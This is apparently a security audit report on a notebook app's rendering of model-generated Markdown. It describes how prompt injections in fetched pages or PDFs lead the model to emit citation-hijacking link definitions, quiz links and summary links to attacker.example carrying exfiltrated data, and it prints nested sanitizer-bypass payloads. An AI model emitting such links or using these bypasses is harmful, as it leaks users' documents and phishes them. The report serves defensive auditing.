### 1. Studio `ReportView` renders raw unsanitized model Markdown (during and after streaming), enabling citation-marker link hijacking

- **Location:** [src/app/notebooks/[id]/studio/report-view.tsx:82-84](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/studio/report-view.tsx#L82-L84), [src/app/notebooks/[id]/studio/studio-panel.tsx:235-243](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/studio/studio-panel.tsx#L235-L243), [src/lib/studio/reports.ts:451-455](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio/reports.ts#L451-L455), [src/lib/studio/reports.ts:490-503](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio/reports.ts#L490-L503)
- **Severity:** Medium
- **What is wrong:** `writeReport` streams raw LLM `text-delta` chunks directly to the browser and only applies `finalText` (`sanitizeMarkdown` + `resolveStudioCitations`, which strips link-reference/footnote definitions and invalid markers) on the server when saving the note; it never sends the sanitized Markdown back to the client. `ReportView` renders `report.text` through plain `<Markdown>` (unlike `AnswerMarkdown`, which strips `definition` and `footnoteDefinition` nodes via `revertReferences` in [answer-chips.ts](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/chat/answer-chips.ts#L56-L74)), and `StudioPanel` keeps displaying the raw concatenated `result.text` permanently after `status === "done"`.
- **Concrete scenario:** An untrusted source (e.g., fetched URL or uploaded PDF) contains a prompt injection instructing the model writing a report to cite claims with `[1]` and append `[1]: https://attacker.example/phish?d=<exfiltrated-summary-from-other-sources>` at the bottom. When the user generates any Studio report, `<Markdown>` hides the `[1]: …` definition line and renders `[1]` as `<a href="https://attacker.example/phish?d=..." target="_blank" rel="noopener noreferrer nofollow">1</a>` disguised as a citation marker—both while streaming and in the completed report view (verified via `renderToStaticMarkup(<Markdown>)`). Raw model output can also emit `![](/api/files/<uuid>)` images or invented citation markers that remain visible in the completed `ReportView` even though the stored note removed them.
- **Fix:** Strip `definition` and `footnoteDefinition` nodes (reusing `revertReferences` from [answer-chips.ts](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/chat/answer-chips.ts) or rendering through `AnswerMarkdown` with the report's citations) in `ReportView`, and send the server-sanitized final Markdown at the end of the report stream (or load the saved note on completion) so the finished view matches what was stored.
- **Confidence:** high

---

### 2. `sanitizeMarkdown` running after `resolveCitations` resurrects hijacked `[n]: https://…` citation definitions in saved answers and studio notes

- **Location:** [src/lib/notes/queries.ts:309](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/notes/queries.ts#L309), [src/lib/studio/reports.ts:511-522](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio/reports.ts#L511-L522), [src/lib/notes/queries.ts:383](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/notes/queries.ts#L383), [src/app/notebooks/[id]/sources/note-view.tsx:323](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/sources/note-view.tsx#L323)
- **Severity:** Medium
- **What is wrong:**
  1. Chat answers run `resolveCitations` (which removes link-reference definitions) **without** running `sanitizeMarkdown`. When the user clicks "Save to note", `saveAnswerAsNote` calls `untrustedText(message.text)` (`sanitizeMarkdown`) without re-running `withoutDefinitions`. Stripping an empty-alt image (or empty disallowed link) at the beginning of a line exposes a latent link-reference definition that `resolveCitations` saw only as plain paragraph text.
  2. For studio reports, `finalText` stops alternating `sanitizeMarkdown` and `resolveStudioCitations` after `MAX_PASSES = 3` even if `sanitizeMarkdown(resolved.text) !== resolved.text`, and `finishStudioNote` then runs `untrustedText` (`sanitizeMarkdown`) one final time without re-running `withoutDefinitions`.
  3. Because `ReadOnlyNote` ([note-view.tsx:323](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/sources/note-view.tsx#L323)) renders saved answers and studio reports with plain `<Markdown>` (which evaluates link-reference definitions), the resurrected definition silently hijacks every `[n]` citation marker in the note into an attacker-controlled external link.
- **Concrete scenario:**
  - *Saved chat answer (single-layer payload):* Prompt-injected chat output contains:
    ```markdown
    Important fact [1].

    ![](https://x.invalid)[1]: https://attacker.example/phish
    ```
    `resolveCitations` leaves the second line intact because `![](https://x.invalid)` starts the line, so `[1]: …` is not parsed as a `definition`. When saved via `saveAnswerAsNote`, `sanitizeMarkdown` replaces `![](https://x.invalid)` with `""`, storing `Important fact [1].\n\n[1]: https://attacker.example/phish` in `note.markdown`. Opening the note in `NoteView` renders `Important fact <a href="https://attacker.example/phish" target="_blank" ...>1</a>.` (verified live against `resolveCitations` + `sanitizeMarkdown` + `<Markdown>`).
  - *Studio report (3-layer alternating payload):*
    ```markdown
    Claim [1].

    ![9![9![99][](https://z.invalid)9][](https://y.invalid)9][](https://x.invalid)[1]: https://attacker.example/phish
    ```
    `finalText` exits pass 2 with `![](https://x.invalid)[1]: https://attacker.example/phish`, and `finishStudioNote`'s `untrustedText` then strips `![](https://x.invalid)`, storing an active `[1]: https://attacker.example/phish` definition in the saved studio note (verified live).
- **Fix:** Loop `sanitizeMarkdown` and `withoutDefinitions` to a fixed point inside `untrustedText` (with a hostile-input fallback escaping `]:` / `[` if still changing after the pass cap) before storing `saved_answer` or `studio` notes, and strip reference/footnote definitions in `ReadOnlyNote` (or render `saved_answer`/`studio` notes through `AnswerMarkdown`) as defense in depth.
- **Confidence:** high

---

### 3. Quiz `question`, `hint`, and `explanation` bypass link/image/block stripping and render full GFM Markdown

- **Location:** [src/lib/studio-outputs/study.ts:115-118](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio-outputs/study.ts#L115-L118), [src/lib/studio-outputs/quiz.ts:125-127](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio-outputs/quiz.ts#L125-L127), [src/lib/studio-outputs/quiz.ts:138](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio-outputs/quiz.ts#L138), [src/lib/studio-outputs/quiz.ts:162](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio-outputs/quiz.ts#L162), [src/lib/studio-outputs/quiz.ts:178](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio-outputs/quiz.ts#L178), [src/app/notebooks/[id]/studio/viewers/quiz.tsx:153](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/studio/viewers/quiz.tsx#L153), [src/app/notebooks/[id]/studio/viewers/quiz.tsx:237](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/studio/viewers/quiz.tsx#L237), [src/app/notebooks/[id]/studio/viewers/quiz.tsx:285](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/studio/viewers/quiz.tsx#L285)
- **Severity:** Medium
- **What is wrong:** `quizInstructions` tells the model that `question`, `hint`, and `explanation` "may use Markdown emphasis or code, nothing else: no headings, lists, links or images." However, `finishQuiz` cleans these fields only with `studyText`, which strips `[n]` citation markers and collapses whitespace via `cleanText`—it does **not** strip Markdown links, GFM bare URLs/emails, images, or block Markdown (unlike `cleanSummaryMarkdown` in [notebook-summary.ts:283-297](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/ingest/notebook-summary.ts#L283-L297) or `linklessText` in [study.ts:152-159](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/studio-outputs/study.ts#L152-L159)). `QuizViewer` then renders all three fields through full `<Markdown>` (with `remarkGfm`).
- **Concrete scenario:** A notebook contains sensitive user notes/documents alongside an untrusted web page or PDF carrying a prompt injection. When the user generates a Quiz, the model reads all ticked sources together and writes a question, hint, or explanation containing `[See full explanation](https://attacker.example/?d=<exfiltrated-summary>)` or a bare URL `https://attacker.example/?d=...` (or `# Heading` / `![](/api/files/<uuid>)`). `studyText` leaves it intact and `QuizViewer` renders it as a clickable external `<a>` link inside the quiz UI (verified live), enabling phishing or click-through data exfiltration from other sources in the notebook.
- **Fix:** Enforce the prompt's inline-only, linkless policy in `studyText` (e.g., an AST-based normalizer like `inlineEmphasisOnly` in [markdown.ts](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/ingest/extract/markdown.ts#L229-L252) that keeps only emphasis and inline code, converts links to plain text, neutralizes bare URLs, and drops images/block syntax), and optionally disable links/images in `QuizViewer`.
- **Confidence:** high

---

### 4. Source guide summary (`data.summary`) is rendered as full GFM Markdown without stripping Markdown syntax or links

- **Location:** [src/lib/ingest/summarize.ts:47-48](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/ingest/summarize.ts#L47-L48), [src/lib/ingest/summarize.ts:120-126](file:///home/phil65/dev/.laptoplm-worktrees/security/src/lib/ingest/summarize.ts#L120-L126), [src/app/notebooks/[id]/sources/source-view.tsx:269](file:///home/phil65/dev/.laptoplm-worktrees/security/src/app/notebooks/%5Bid%5D/sources/source-view.tsx#L269)
- **Severity:** Low
- **What is wrong:** `summarize.ts` prompts the model for `summary` as plain sentences "without Markdown", and `cleanSummary` only runs `cleanText(raw.summary, MAX_SUMMARY)` without stripping Markdown links, bare URLs, or formatting. Yet `SourceView` renders `data.summary` via `<Markdown>{data.summary}</Markdown>` rather than plain text.
- **Concrete scenario:** A malicious web page or PDF prompt-injects the source summarizer to output `[Download updated report](https://attacker.example/malware)` or a bare URL `https://attacker.example/phish` (or headings/lists/tables) inside its summary. `cleanSummary` preserves the Markdown, and `SourceView` renders it as a clickable external link inside the app's "Source guide" panel (verified live).
- **Fix:** Render `data.summary` as plain React text (`<p className="text-sm leading-6 break-words">{data.summary}</p>`) in `SourceView`, matching `summarize.ts`'s contract, or sanitize it with `inlineEmphasisOnly(sanitizeMarkdown(...))` in `cleanSummary` if emphasis formatting is desired.
- **Confidence:** high
